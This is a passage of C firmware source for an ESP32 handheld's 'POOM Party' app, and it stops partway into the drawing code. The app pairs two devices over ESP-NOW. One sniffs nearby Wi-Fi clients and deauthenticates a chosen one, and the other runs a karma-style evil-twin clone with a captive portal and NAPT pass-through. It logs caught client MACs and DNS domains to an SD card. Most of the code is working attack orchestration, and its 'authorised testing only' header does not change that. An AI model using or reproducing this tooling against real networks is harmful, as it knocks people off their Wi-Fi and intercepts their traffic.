// SPDX-License-Identifier: MIT
// Copyright (c) 2026 THE POOM
//
// ============================================================================
//  AUTHORISED TESTING ONLY.
//  POOM Party is a two-device Wi-Fi exercise (evil twin + targeted deauth +
//  optional upstream pass-through) for a controlled lab: networks and client
//  devices you own, or are explicitly authorised to assess. Not for use
//  against third parties. A one-screen confirm gates launch.
// ============================================================================
//
// BEAST > POOM PARTY. One app, two roles chosen on-device after two POOMs pair
// over ESP-NOW:
//   TWIN  - karma-style clone (reuses poom_wifi_karma + captive client tracking)
//           with optional upstream pass-through via NAPT; clone-only fallback
//           when no same-channel uplink is available.
//   EVIL  - targeted per-client deauth (reuses poom_wifi_attacks) that pushes a
//           chosen client onto the clone, then Guards once Twin confirms.
//
// The two POOMs share one operating channel and a caught-client set over
// ESP-NOW so neither re-targets a client that is already on the clone.

#include "menu_poom_party.h"

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/stat.h>

#include "esp_err.h"
#include "esp_now.h"
#include "esp_wifi.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "Arduboy2.h"
#include "poom_sbus.h"
#include "poom_wifi_ctrl.h"
#include "poom_wifi_karma.h"
#include "poom_wifi_captive.h"
#include "poom_wifi_attacks.h"
#include "menu_wifi_detector_oui.h"
#include "poom_wifi_profile_store.h"
#include "sd_card.h"

#define POOM_MENU_RESUME_TOPIC "poom/menu/resume"
#define PP_BUTTON_TOPIC        "input/button"
#define PP_SBUS_USER           "menu_poom_party"

#define PP_REFRESH_MS          (200U)
#define PP_STACK               (4096U)
#define PP_PRIO                (4U)

/* Fixed control/pairing channel: ESP-NOW stays here until Evil picks a target
 * and tells Twin the operating channel. Keep it a legal 2.4 GHz channel. */
#define PP_CONTROL_CHANNEL     (6U)

/* Pairing identity: both POOMs flashed with the same build share this magic so
 * they trust each other. Lab use; no ESP-NOW encryption. */
static const uint8_t PP_MAGIC[4] = {'P', 'P', 'T', '1'};

/* Auto-sweep timing. */
#define PP_SWEEP_DWELL_MS      (6000U)   /* wait for Twin to confirm a catch   */
#define PP_GUARD_RENUDGE_MS    (4000U)   /* min gap between Guard re-nudges     */

#define PP_MAX_CLIENTS         (8U)      /* clients Evil tracks for a target AP */
#define PP_MAX_CAUGHT          (8U)
#define PP_MAX_ALL             (48U)     /* clients the all-area EVIL scan lists */
#define PP_UPLINK_TIMEOUT_MS   (12000U)  /* give up waiting for a Twin uplink IP */
#define PP_SCAN_PASSES         (3U)      /* channel-hop passes per all-area scan */
#define PP_SCAN_DWELL_MS       (300U)    /* dwell per channel, long enough to catch
                                            idle clients that speak sporadically */

#define PP_SD_DIR              SD_CARD_PATH "/poom_party"
#define PP_SD_CLIENTS          PP_SD_DIR "/clients.txt"
#define PP_SD_DNS              PP_SD_DIR "/dns.txt"
#define PP_SD_HTTP             PP_SD_DIR "/http.txt"

/* Custom captive-portal page (Twin "Custom Page: ON"). Served verbatim when
 * present; the captive root handler falls back to the built-in page if the file
 * is missing, so ON is always safe. */
#define PP_PORTAL_PATH         SD_CARD_PATH "/poom/portal.html"

#ifndef BTN_A
#define BTN_A (0U)
#endif
#ifndef BTN_B
#define BTN_B (1U)
#endif
#ifndef BTN_LEFT
#define BTN_LEFT (2U)
#endif
#ifndef BTN_RIGHT
#define BTN_RIGHT (3U)
#endif
#ifndef BTN_UP
#define BTN_UP (4U)
#endif
#ifndef BTN_DOWN
#define BTN_DOWN (5U)
#endif
#ifndef BUTTON_SINGLE_CLICK
#define BUTTON_SINGLE_CLICK (4U)
#endif

/* ---- ESP-NOW control protocol -------------------------------------------- */
typedef enum
{
    PP_MSG_HELLO = 1,     /* pairing beacon / ack                             */
    PP_MSG_SET_CHANNEL,   /* operating channel announce (Evil -> Twin)        */
    PP_MSG_CLONING,       /* Twin -> Evil: cloning this SSID (info)           */
    PP_MSG_CLIENT_JOINED, /* Twin -> Evil: this client joined the clone       */
    PP_MSG_TARGETING,     /* Evil -> Twin: now pushing this client            */
    PP_MSG_RENUDGE,       /* Twin -> Evil: client drifted back, nudge it      */
    PP_MSG_HEARTBEAT,     /* liveness                                         */
    PP_MSG_TARGET_CAUGHT, /* Twin -> Evil: target is on the clone, hold deauth*/
    PP_MSG_TARGET_LEFT,   /* Twin -> Evil: target dropped off, resume deauth  */
} pp_msg_type_t;

typedef struct __attribute__((packed))
{
    uint8_t magic[4];
    uint8_t type;        /* pp_msg_type_t                                     */
    uint8_t channel;     /* operating channel (SET_CHANNEL / HELLO)           */
    uint8_t role;        /* sender role: 0 none, 1 twin, 2 evil               */
    uint8_t client[6];   /* client MAC for CLIENT_JOINED / TARGETING / RENUDGE*/
    char    ssid[33];    /* for CLONING (info only)                           */
} pp_packet_t;

typedef enum { PP_ROLE_NONE = 0, PP_ROLE_TWIN = 1, PP_ROLE_EVIL = 2 } pp_role_t;

typedef enum
{
    PP_SCREEN_CONFIRM = 0,
    PP_SCREEN_PAIRING,
    PP_SCREEN_ROLE,
    /* Twin */
    PP_SCREEN_TWIN_STATUS,
    PP_SCREEN_TWIN_UPLINK,    /* pick a saved Wi-Fi as the pass-through uplink */
    /* Evil */
    PP_SCREEN_EVIL_ALL,       /* all clients in the area (OUI/MAC), pick one  */
    PP_SCREEN_EVIL_SCAN,      /* scanning / pick AP                           */
    PP_SCREEN_EVIL_CLIENTS,   /* pick client(s) on the AP                     */
    PP_SCREEN_EVIL_MODE,      /* targeted vs auto sweep                       */
    PP_SCREEN_EVIL_RUN,       /* deauthing                                    */
    PP_SCREEN_EVIL_GUARD,     /* holding / DNS feed                           */
} pp_screen_t;

/* ---- module state -------------------------------------------------------- */
static bool s_active = false;
static bool s_buttons_subscribed = false;
static bool s_exit_requested = false;
static TaskHandle_t s_task = NULL;

static pp_screen_t s_screen = PP_SCREEN_CONFIRM;
static pp_role_t s_role = PP_ROLE_NONE;
static uint8_t s_role_sel = 0U;         /* 0 = TWIN, 1 = EVIL on the select UI */

static bool s_link_up = false;          /* esp_now initialised by this app     */
static bool s_paired = false;
static uint8_t s_partner_mac[6] = {0};
static uint8_t s_op_channel = PP_CONTROL_CHANNEL;

/* Evil: scanned APs + chosen target + client list + caught set. */
static wifi_ap_record_t s_aps[16];
static uint16_t s_ap_count = 0U;
static uint16_t s_ap_sel = 0U;
static uint16_t s_ap_scroll = 0U;
static wifi_ap_record_t s_target_ap = {0};
static bool s_target_ap_valid = false;

static uint8_t s_clients[PP_MAX_CLIENTS][6];
static uint16_t s_client_count = 0U;
static uint16_t s_client_sel = 0U;

/* All-area client scan (EVIL default): every station seen talking to any AP,
 * with the AP it is on and the channel it was heard on, so a pick carries
 * everything deauth needs. Vendor shown by OUI (LEFT toggles to MAC), like the
 * WIFI DETECT / FOX HUNT client lists. */
static uint8_t s_all_clients[PP_MAX_ALL][6];
static uint8_t s_all_bssid[PP_MAX_ALL][6];
static uint8_t s_all_ch[PP_MAX_ALL];
static uint16_t s_all_count = 0U;
static uint16_t s_all_sel = 0U;
static uint16_t s_all_scroll = 0U;
static bool s_show_mac = false;         /* false = OUI vendor, true = full MAC  */
static bool s_evil_broad = false;       /* target came from the all-area scan   */
static uint8_t s_caught[PP_MAX_CAUGHT][6];
static uint16_t s_caught_count = 0U;
static bool s_sweep_mode = false;       /* false = targeted, true = auto sweep */
static uint8_t s_sweep_cycle = 0U;      /* 0 = one pass, 1 = keep cycling      */
static bool s_evil_running = false;
static bool s_guard = false;
static uint16_t s_sweep_idx = 0U;
static uint32_t s_sweep_mark_ms = 0U;
static uint32_t s_guard_mark_ms = 0U;
static bool s_renudge_req = false;      /* Twin asked Evil to re-nudge a drift */
static uint32_t s_deauth_pulses = 0U;

/* Evil: once the Twin confirms the target is on the clone it tells us to hold
 * the deauth (the frames were slowing the caught client's new uplink). If the
 * target later leaves the clone the Twin tells us to resume, to pull it back.
 * Both signals are re-sent on the Twin's heartbeat, so a single lost packet in
 * the (now quieter) air does not strand Evil in the wrong state. */
static bool s_evil_target_caught = false;
static bool s_evil_resume_req = false;

/* Twin. */
static char s_twin_ssid[33] = {0};
static bool s_twin_target_acquired = false;
static bool s_passthrough = false;      /* NAPT enabled and uplink has IP      */
static bool s_passthrough_tried = false;
static uint8_t s_twin_client[6] = {0};
static bool s_twin_have_client = false;
static bool s_twin_custom_page = false;  /* Twin "Custom Page: ON/OFF", default OFF */

/* Target hand-off from Evil: the client MAC Evil said it is pushing onto the
 * clone (PP_MSG_TARGETING). Shown on the Twin screen so it is clear the two
 * POOMs are coordinating, and flagged when that exact client actually joins. */
static uint8_t s_twin_from_evil[6] = {0};
static bool s_twin_from_evil_valid = false;
static bool s_twin_got_target = false;
/* Recomputed each poll: is the designated target currently on the clone? Drives
 * the CAUGHT/LEFT signal to Evil and the "GOT TARGET"/"TARGET LEFT" line. */
static bool s_twin_target_present = false;

/* Twin uplink picker: choose a saved Wi-Fi profile as the STA uplink so the
 * clone can pass clients through (NAPT). No keyboard here - networks are saved
 * in Settings > WIFI PROFILES. */
static poom_wifi_profile_t s_uplinks[POOM_WIFI_PROFILE_MAX];
static uint16_t s_uplink_count = 0U;
static uint16_t s_uplink_sel = 0U;
static uint16_t s_uplink_scroll = 0U;
static bool s_uplink_connecting = false;
static uint32_t s_uplink_mark_ms = 0U;
static char s_uplink_ssid[POOM_WIFI_PROFILE_SSID_CAP] = {0};

/* Live scan progress (set by the blocking scan running in the button task; read
 * by the draw task so the screen shows "Scanning..." instead of looking hung). */
static volatile bool s_scanning = false;
static volatile uint8_t s_scan_ch = 0U;
static volatile uint8_t s_scan_pass = 0U;

/* DNS feed (shown on Guard / Twin). Small ring of recent domains. */
#define PP_DNS_FEED_MAX (6U)
static char s_dns_feed[PP_DNS_FEED_MAX][40];
static uint16_t s_dns_feed_count = 0U;
static uint32_t s_dns_total = 0U;

static char s_banner[24] = {0};         /* transient status line               */

/* ---- forward decls ------------------------------------------------------- */
static void pp_button_cb_(const poom_sbus_msg_t *msg, void *user);
static void pp_exit_(void);
static void pp_draw_(void);
static bool pp_mac_eq_(const uint8_t *a, const uint8_t *b);
static bool pp_is_caught_(const uint8_t *mac);
static void pp_add_caught_(const uint8_t *mac);

/* ========================================================================== */
/*  Small helpers                                                             */
/* ========================================================================== */
static bool pp_mac_eq_(const uint8_t *a, const uint8_t *b)
{
    return (memcmp(a, b, 6) == 0);
}

static uint32_t pp_now_ms_(void)
{
    return (uint32_t)(esp_timer_get_time() / 1000);
}

static bool pp_is_caught_(const uint8_t *mac)
{
    for (uint16_t i = 0U; i < s_caught_count; i++)
    {
        if (pp_mac_eq_(s_caught[i], mac)) return true;
    }
    return false;
}

static void pp_add_caught_(const uint8_t *mac)
{
    if (pp_is_caught_(mac)) return;
    if (s_caught_count < PP_MAX_CAUGHT)
    {
        memcpy(s_caught[s_caught_count], mac, 6);
        s_caught_count++;
    }
}

/* ========================================================================== */
/*  SD capture                                                                */
/* ========================================================================== */
static bool pp_sd_ready_(void)
{
    if (!sd_card_is_mounted())
    {
        if (sd_card_mount() != ESP_OK) return false;
    }
    (void)mkdir(PP_SD_DIR, 0777); /* ok if it already exists */
    return true;
}

static void pp_log_line_(const char *path, const char *line)
{
    if (!pp_sd_ready_()) return;
    FILE *f = fopen(path, "a");
    if (f == NULL) return;
    (void)fprintf(f, "%s\n", line);
    (void)fclose(f);
}

static void pp_log_client_caught_(const uint8_t *mac, const char *ssid)
{
    char line[96];
    (void)snprintf(line, sizeof(line),
                   "%lu,%02X:%02X:%02X:%02X:%02X:%02X,%.32s",
                   (unsigned long)pp_now_ms_(),
                   mac[0], mac[1], mac[2], mac[3], mac[4], mac[5],
                   (ssid != NULL) ? ssid : "");
    pp_log_line_(PP_SD_CLIENTS, line);
}

/* DNS feed: record a domain seen for the on-screen feed and the SD log.
 * NOTE: wiring a real DNS tap into the pass-through path is an on-device step
 * (see docs/poom_party.md). pp_dns_record_() is the single entry point for it,
 * so the UI + SD log are ready the moment a tap calls it. */
static void pp_dns_record_(const char *domain)
{
    if ((domain == NULL) || (domain[0] == '\0')) return;
    s_dns_total++;
    /* de-dup against the newest entry to keep the feed readable */
    if ((s_dns_feed_count > 0U) &&
        (strncmp(s_dns_feed[(s_dns_feed_count - 1U) % PP_DNS_FEED_MAX], domain, 39) == 0))
    {
        return;
    }
    uint16_t slot = s_dns_feed_count % PP_DNS_FEED_MAX;
    (void)snprintf(s_dns_feed[slot], sizeof(s_dns_feed[slot]), "%.39s", domain);
    s_dns_feed_count++;

    char line[64];
    (void)snprintf(line, sizeof(line), "%lu,%.48s", (unsigned long)pp_now_ms_(), domain);
    pp_log_line_(PP_SD_DNS, line);
}

/* ========================================================================== */
/*  ESP-NOW control link (raw esp_now_*, layered on whatever Wi-Fi the role    */
/*  already brought up in APSTA; does NOT seize/tear down Wi-Fi).              */
/* ========================================================================== */
static const uint8_t PP_BCAST[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};

static void pp_link_add_peer_(const uint8_t *mac, uint8_t channel)
{
    esp_now_peer_info_t peer = {0};
    memcpy(peer.peer_addr, mac, 6);
    peer.ifidx = WIFI_IF_AP;   /* APSTA is up in both roles; AP ifx is stable */
    peer.channel = channel;
    peer.encrypt = false;
    if (esp_now_is_peer_exist(mac)) (void)esp_now_del_peer(mac);
    (void)esp_now_add_peer(&peer);
}

static void pp_link_rx_cb_(const esp_now_recv_info_t *info, const uint8_t *data, int len)
{
    pp_packet_t pkt;
    if ((info == NULL) || (data == NULL) || (len < (int)sizeof(pp_packet_t))) return;
    memcpy(&pkt, data, sizeof(pkt));
    if (memcmp(pkt.magic, PP_MAGIC, 4) != 0) return;

    /* Learn/confirm the partner. Pair on the first HELLO *or* HEARTBEAT heard
     * from a partner: whichever POOM hears the other first flips its own beacon
     * to HEARTBEAT, so the second POOM has to be able to pair on a heartbeat
     * too - otherwise it would sit on "Searching for the other POOM..." for
     * ever. */
    if (!s_paired && ((pkt.type == PP_MSG_HELLO) || (pkt.type == PP_MSG_HEARTBEAT)))
    {
        memcpy(s_partner_mac, info->src_addr, 6);
        s_paired = true;
        pp_link_add_peer_(s_partner_mac, s_op_channel);
        return;
    }
    if (!s_paired || !pp_mac_eq_(info->src_addr, s_partner_mac)) return;

    switch (pkt.type)
    {
        case PP_MSG_SET_CHANNEL:
            if ((pkt.channel >= 1U) && (pkt.channel <= 13U))
            {
                s_op_channel = pkt.channel;
                (void)poom_wifi_ctrl_set_channel(s_op_channel);
                pp_link_add_peer_(s_partner_mac, s_op_channel);
            }
            break;
        case PP_MSG_CLONING:
            pkt.ssid[32] = '\0';
            break;
        case PP_MSG_CLIENT_JOINED:
            /* Evil: Twin caught a client on the clone. Record it, and if we are
             * actively deauthing a single target, treat it as the catch and hold
             * deauth now - don't wait for the heartbeat CAUGHT, and don't require
             * the clone-side MAC to equal the deauth target's, because a modern
             * client joins an open SSID with a randomised MAC. */
            pp_add_caught_(pkt.client);
            if (s_role == PP_ROLE_EVIL && s_evil_running && !s_sweep_mode)
            {
                s_evil_target_caught = true;
                s_evil_resume_req = false;
            }
            break;
        case PP_MSG_TARGETING:
            /* Twin: Evil told us which client it is pushing onto the clone.
             * Remember it so the Twin screen can show the target and flag it
             * the moment that exact client joins. */
            memcpy(s_twin_from_evil, pkt.client, 6);
            s_twin_from_evil_valid = true;
            break;
        case PP_MSG_RENUDGE:
            /* Evil (guard): Twin says client drifted back; allow one nudge. */
            s_renudge_req = true;
            break;
        case PP_MSG_TARGET_CAUGHT:
            /* Evil: target confirmed on the clone. Hold deauth so the caught
             * client's new uplink is not jammed; the task loop drops to Guard. */
            s_evil_target_caught = true;
            s_evil_resume_req = false;
            break;
        case PP_MSG_TARGET_LEFT:
            /* Evil: target left the clone. Resume deauth to pull it back. */
            s_evil_target_caught = false;
            s_evil_resume_req = true;
            break;
        case PP_MSG_HEARTBEAT:
        default:
            break;
    }
}

static esp_err_t pp_link_start_(uint8_t channel)
{
    if (s_link_up) return ESP_OK;
    /* Wi-Fi must already be up (APSTA) by the time this is called. */
    esp_err_t err = esp_now_init();
    if (err != ESP_OK) return err;
    (void)esp_now_register_recv_cb(pp_link_rx_cb_);
    pp_link_add_peer_(PP_BCAST, channel);
    s_link_up = true;
    return ESP_OK;
}

static void pp_link_stop_(void)
{
    if (!s_link_up) return;
    (void)esp_now_unregister_recv_cb();
    (void)esp_now_deinit();
    s_link_up = false;
}

static void pp_send_(uint8_t type, uint8_t channel, const uint8_t *client, const char *ssid)
{
    if (!s_link_up) return;
    pp_packet_t pkt = {0};
    memcpy(pkt.magic, PP_MAGIC, 4);
    pkt.type = type;
    pkt.channel = channel;
    pkt.role = (uint8_t)s_role;
    if (client != NULL) memcpy(pkt.client, client, 6);
    if (ssid != NULL) (void)snprintf(pkt.ssid, sizeof(pkt.ssid), "%.32s", ssid);
    const uint8_t *dst = s_paired ? s_partner_mac : PP_BCAST;
    (void)esp_now_send(dst, (const uint8_t *)&pkt, sizeof(pkt));
}

/* ========================================================================== */
/*  Wi-Fi bring-up shared by both roles (APSTA, so AP + STA + ESP-NOW coexist) */
/* ========================================================================== */
static esp_err_t pp_wifi_bringup_(uint8_t channel)
{
    esp_err_t err = poom_wifi_ctrl_init_apsta(); /* idempotent */
    if (err != ESP_OK) return err;
    (void)poom_wifi_ctrl_set_channel(channel);
    return ESP_OK;
}

/* ========================================================================== */
/*  Evil: AP scan + client discovery (promiscuous) + deauth                   */
/* ========================================================================== */
static void pp_evil_scan_aps_(void)
{
    wifi_scan_config_t cfg = {0};
    cfg.show_hidden = true;
    s_ap_count = 0U;
    s_ap_sel = 0U;
    s_ap_scroll = 0U;

    s_scanning = true;
    esp_err_t scan_err = esp_wifi_scan_start(&cfg, true);
    if (scan_err != ESP_OK) { s_scanning = false; return; }
    uint16_t num = (uint16_t)(sizeof(s_aps) / sizeof(s_aps[0]));
    if (esp_wifi_scan_get_ap_records(&num, s_aps) != ESP_OK) { num = 0U; }
    s_ap_count = num;
    s_scanning = false;
}

/* Promiscuous client sniff: collect station MACs seen talking to the target
 * BSSID. Runs for a short window, then stops promiscuous. */
static void pp_sniff_rx_cb_(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if ((buf == NULL) || (type != WIFI_PKT_DATA)) return;
    const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
    if (p->rx_ctrl.sig_len < 24) return;
    const uint8_t *h = p->payload;
    const uint8_t *addr1 = &h[4];   /* RA / dest  */
    const uint8_t *addr2 = &h[10];  /* TA / src   */
    const uint8_t *addr3 = &h[16];  /* BSSID      */
    const uint8_t *bssid = s_target_ap.bssid;

    const uint8_t *client = NULL;
    if (pp_mac_eq_(addr3, bssid))
    {
        /* to-DS or from-DS: the non-BSSID of addr1/addr2 is the client */
        if (!pp_mac_eq_(addr1, bssid) && (addr1[0] & 0x01) == 0U) client = addr1;
        else if (!pp_mac_eq_(addr2, bssid) && (addr2[0] & 0x01) == 0U) client = addr2;
    }
    if (client == NULL) return;

    for (uint16_t i = 0U; i < s_client_count; i++)
    {
        if (pp_mac_eq_(s_clients[i], client)) return;
    }
    if (s_client_count < PP_MAX_CLIENTS)
    {
        memcpy(s_clients[s_client_count], client, 6);
        s_client_count++;
    }
}

static void pp_evil_sniff_clients_(void)
{
    s_client_count = 0U;
    s_client_sel = 0U;
    if (!s_target_ap_valid) return;
    s_scanning = true;
    s_scan_pass = 1U;
    s_scan_ch = (uint8_t)s_target_ap.primary;
    (void)poom_wifi_ctrl_set_channel((uint8_t)s_target_ap.primary);
    /* Force a mgmt+data filter so a narrow filter left by a previous deauth or
     * scan can't starve this sniff of the client data frames it needs. */
    wifi_promiscuous_filter_t filt;
    filt.filter_mask = (uint32_t)(WIFI_PROMIS_FILTER_MASK_MGMT |
                                  WIFI_PROMIS_FILTER_MASK_DATA);
    (void)esp_wifi_set_promiscuous_filter(&filt);
    (void)poom_wifi_ctrl_set_promiscuous_rx_cb(pp_sniff_rx_cb_);
    (void)poom_wifi_ctrl_set_promiscuous(true);
    /* short dwell to gather clients; blocks the task briefly */
    vTaskDelay(pdMS_TO_TICKS(3000));
    (void)poom_wifi_ctrl_set_promiscuous(false);
    (void)poom_wifi_ctrl_set_promiscuous_rx_cb(NULL);
    s_scanning = false;
}

/* All-area client sniff: unlike pp_sniff_rx_cb_ (which only keeps stations
 * talking to one chosen BSSID), this records every station on any AP, with the
 * AP it is on and the channel it was heard on. That is what lets EVIL list all
 * clients in range without picking a network first, and still have the BSSID +
 * channel a targeted deauth needs. */
static const uint8_t PP_BSSID_NONE[6] = {0, 0, 0, 0, 0, 0};

static void pp_sniff_all_rx_cb_(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (buf == NULL) return;
    if ((type != WIFI_PKT_DATA) && (type != WIFI_PKT_MGMT)) return;
    const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
    if (p->rx_ctrl.sig_len < 24) return;
    const uint8_t *h = p->payload;
    const uint8_t fc0 = h[0];
    const uint8_t fc1 = h[1];
    const uint8_t ftype = (uint8_t)((fc0 >> 2) & 0x03U);
    const uint8_t fsub  = (uint8_t)((fc0 >> 4) & 0x0FU);
    const uint8_t *addr1 = &h[4];   /* RA */
    const uint8_t *addr2 = &h[10];  /* TA / SA */

    const uint8_t *client = NULL;
    const uint8_t *bssid  = NULL;

    if (type == WIFI_PKT_MGMT)
    {
        /* Only probe requests (mgmt subtype 4) carry a station we care about;
         * they surface idle/unassociated clients that send no data. The sender
         * (addr2) is the station; it has no BSSID yet. */
        if ((ftype != 0U) || (fsub != 4U)) return;
        client = addr2;
        bssid  = PP_BSSID_NONE;
    }
    else /* WIFI_PKT_DATA */
    {
        const bool to_ds   = (fc1 & 0x01U) != 0U;
        const bool from_ds = (fc1 & 0x02U) != 0U;
        if (to_ds && !from_ds)      { client = addr2; bssid = addr1; } /* STA -> AP */
        else if (!to_ds && from_ds) { client = addr1; bssid = addr2; } /* AP -> STA */
        else return;                                                   /* ad-hoc/WDS */
        if (pp_mac_eq_(client, bssid)) return;
    }

    if ((client[0] & 0x01U) != 0U) return;   /* multicast/broadcast, not a STA */

    const uint8_t ch = p->rx_ctrl.channel;
    for (uint16_t i = 0U; i < s_all_count; i++)
    {
        if (pp_mac_eq_(s_all_clients[i], client))
        {
            /* already listed: refresh its AP/channel in case it roamed */
            memcpy(s_all_bssid[i], bssid, 6);
            s_all_ch[i] = ch;
            return;
        }
    }
    if (s_all_count < PP_MAX_ALL)
    {
        memcpy(s_all_clients[s_all_count], client, 6);
        memcpy(s_all_bssid[s_all_count], bssid, 6);
        s_all_ch[s_all_count] = ch;
        s_all_count++;
    }
}

static void pp_evil_scan_all_clients_(void)
{
    /* The client list is cleared when the EVIL screen is entered, NOT here, so
     * a rescan (R) accumulates what we see across runs instead of wiping the
     * list each time - stations talk in bursts, so more passes = more found. */
    s_scanning = true;
    s_scan_pass = 0U;
    s_scan_ch = 0U;

    /* A previous app (Karma, Marauder, a sniffer) may have left a narrow
     * promiscuous filter set, which would silently drop the station traffic we
     * need. Force it to management + data: management catches probe requests
     * from idle/unassociated clients, data catches associated/streaming ones -
     * the same frames the working per-AP sniff relies on. */
    wifi_promiscuous_filter_t filt;
    filt.filter_mask = (uint32_t)(WIFI_PROMIS_FILTER_MASK_MGMT |
                                  WIFI_PROMIS_FILTER_MASK_DATA);
    (void)esp_wifi_set_promiscuous_filter(&filt);

    (void)poom_wifi_ctrl_set_promiscuous_rx_cb(pp_sniff_all_rx_cb_);
    (void)poom_wifi_ctrl_set_promiscuous(true);

    /* Channel-hop the 2.4 GHz band for several passes. Busy APs (and his lab)
     * cluster on 1/6/11, so dwell twice as long there - that gives a streaming
     * client the same kind of sit-and-listen the per-AP sniff gets on one
     * channel. The draw task shows the live count + "ch X pass Y/N" so this
     * does not look frozen while it blocks the caller. */
    for (uint8_t pass = 0U; pass < PP_SCAN_PASSES; pass++)
    {
        s_scan_pass = (uint8_t)(pass + 1U);
        for (uint8_t ch = 1U; ch <= 13U; ch++)
        {
            s_scan_ch = ch;
            (void)poom_wifi_ctrl_set_channel(ch);
            uint32_t dwell = PP_SCAN_DWELL_MS;
            if ((ch == 1U) || (ch == 6U) || (ch == 11U)) dwell *= 2U;
            vTaskDelay(pdMS_TO_TICKS(dwell));
        }
    }

    (void)poom_wifi_ctrl_set_promiscuous(false);
    (void)poom_wifi_ctrl_set_promiscuous_rx_cb(NULL);
    /* back to the control channel so ESP-NOW heartbeats keep reaching Twin */
    (void)poom_wifi_ctrl_set_channel(s_op_channel);
    s_scanning = false;
}

static void pp_evil_start_targeted_(void)
{
    if (!s_target_ap_valid || (s_client_count == 0U)) return;
    s_op_channel = (uint8_t)s_target_ap.primary;
    if (s_op_channel < 1U || s_op_channel > 13U) s_op_channel = PP_CONTROL_CHANNEL;
    /* tell Twin the operating channel before we move everything there */
    pp_send_(PP_MSG_SET_CHANNEL, s_op_channel, NULL, NULL);
    vTaskDelay(pdMS_TO_TICKS(150));
    (void)poom_wifi_ctrl_set_channel(s_op_channel);
    pp_link_add_peer_(s_partner_mac, s_op_channel);

    const uint8_t *client = s_clients[s_client_sel];
    pp_send_(PP_MSG_TARGETING, s_op_channel, client, NULL);
    poom_wifi_attacks_deauth_client_start(&s_target_ap, client);
    s_evil_running = true;
    s_guard = false;
    s_deauth_pulses = 0U;
    s_evil_target_caught = false;
    s_evil_resume_req = false;
}

static void pp_evil_stop_(void)
{
    poom_wifi_attacks_stop();
    s_evil_running = false;
    /* The deauth task leaves promiscuous mode ON, parked on the target AP's
     * channel, with whatever promiscuous filter it last used. If we don't undo
     * that, the next client scan starts on a half-configured radio and finds
     * nothing (the "re-scan detects no devices after a deauth" bug). Reset to a
     * clean state: promiscuous off, no rx callback, filter wide open, and back
     * on the operating channel so ESP-NOW heartbeats reach Twin again. */
    (void)poom_wifi_ctrl_set_promiscuous(false);
    (void)poom_wifi_ctrl_set_promiscuous_rx_cb(NULL);
    wifi_promiscuous_filter_t filt;
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
    (void)esp_wifi_set_promiscuous_filter(&filt);
    (void)poom_wifi_ctrl_set_channel(s_op_channel);
}

/* ========================================================================== */
/*  Twin: clone (karma) + client catch + pass-through (NAPT)                  */
/* ========================================================================== */
static void pp_twin_try_passthrough_(void)
{
    s_passthrough_tried = true;
    s_passthrough = false;
    /* Pass-through needs the STA uplink to have an IP on the same (one) radio
     * channel as the clone AP. If it does, enable NAPT on the AP netif so the
     * clone's clients are NAT'd out through the uplink. Otherwise stay
     * clone-only (handled automatically; reflected on screen). */
    if (!poom_wifi_ctrl_sta_has_ip()) return;
    esp_netif_t *ap_netif = esp_netif_get_handle_from_ifkey(CAPTIVE_PORTAL_NET_NAME);
    if (ap_netif == NULL) return;
    if (esp_netif_napt_enable(ap_netif) == ESP_OK)
    {
        s_passthrough = true;
    }
}

static void pp_twin_poll_clients_(void)
{
    poom_wifi_captive_client_t clients[POOM_WIFI_CAPTIVE_MAX_CLIENTS];
    size_t count = 0U;
    if (poom_wifi_captive_get_clients(clients, POOM_WIFI_CAPTIVE_MAX_CLIENTS, &count) != ESP_OK)
    {
        return;
    }
    bool any_online = false;
    for (size_t i = 0U; i < count; i++)
    {
        if (!clients[i].online) continue;
        any_online = true;
        /* Announce each newly seen client once: record it, log it, and tell
         * Evil. Keyed off "new on the clone", not a MAC match, because a client
         * joins the open clone with a randomised MAC. */
        if (!pp_is_caught_(clients[i].mac))
        {
            memcpy(s_twin_client, clients[i].mac, 6);
            s_twin_target_acquired = true;
            pp_add_caught_(clients[i].mac);
            if (s_twin_from_evil_valid && pp_mac_eq_(clients[i].mac, s_twin_from_evil))
            {
                s_twin_got_target = true;
            }
            (void)poom_wifi_karma_get_active_ssid(s_twin_ssid, sizeof(s_twin_ssid));
            pp_log_client_caught_(clients[i].mac, s_twin_ssid);
            pp_send_(PP_MSG_CLIENT_JOINED, s_op_channel, clients[i].mac, NULL);
        }
    }
    /* Live presence of *any* client on the clone, recomputed every poll so a
     * client that leaves and rejoins flips this back correctly. This drives
     * Evil's hold/resume and the Twin connection indicator. */
    s_twin_have_client = any_online;

    /* Recompute whether the designated target (the client Evil is pushing) is
     * currently on the clone. This is what tells Evil to hold or resume deauth,
     * and flips the "GOT TARGET"/"TARGET LEFT" line, including when the client
     * disconnects (e.g. the user reconnects to their real Wi-Fi). */
    bool present = false;
    if (s_twin_from_evil_valid)
    {
        for (size_t i = 0U; i < count; i++)
        {
            if (clients[i].online && pp_mac_eq_(clients[i].mac, s_twin_from_evil))
            {
                present = true;
                break;
            }
        }
    }
    s_twin_target_present = present;
}

static esp_err_t pp_twin_start_(void)
{
    /* Karma handles probe-clone + captive client tracking on APSTA. */
    esp_err_t err = poom_wifi_karma_start();
    if (err != ESP_OK) return err;
    s_twin_target_acquired = false;
    s_twin_have_client = false;
    s_passthrough = false;
    s_passthrough_tried = false;
    s_twin_from_evil_valid = false;
    s_twin_got_target = false;
    s_uplink_connecting = false;
    s_twin_custom_page = false;            /* default to the built-in page */
    poom_wifi_captive_apply_saved_portal(); /* ensure the normal/default page */
    return ESP_OK;
}

static void pp_twin_stop_(void)
{
    (void)poom_wifi_karma_stop();
}

/* Load the saved Wi-Fi profiles into the uplink picker. */
static void pp_uplink_load_(void)
{
    s_uplink_count = 0U;
    poom_wifi_profile_store_load(s_uplinks, POOM_WIFI_PROFILE_MAX, &s_uplink_count);
    if (s_uplink_count > POOM_WIFI_PROFILE_MAX) s_uplink_count = POOM_WIFI_PROFILE_MAX;
    s_uplink_sel = 0U;
    s_uplink_scroll = 0U;
}

/* ========================================================================== */
/*  Drawing                                                                   */
/* ========================================================================== */
static void pp_header_(const char *title)
{
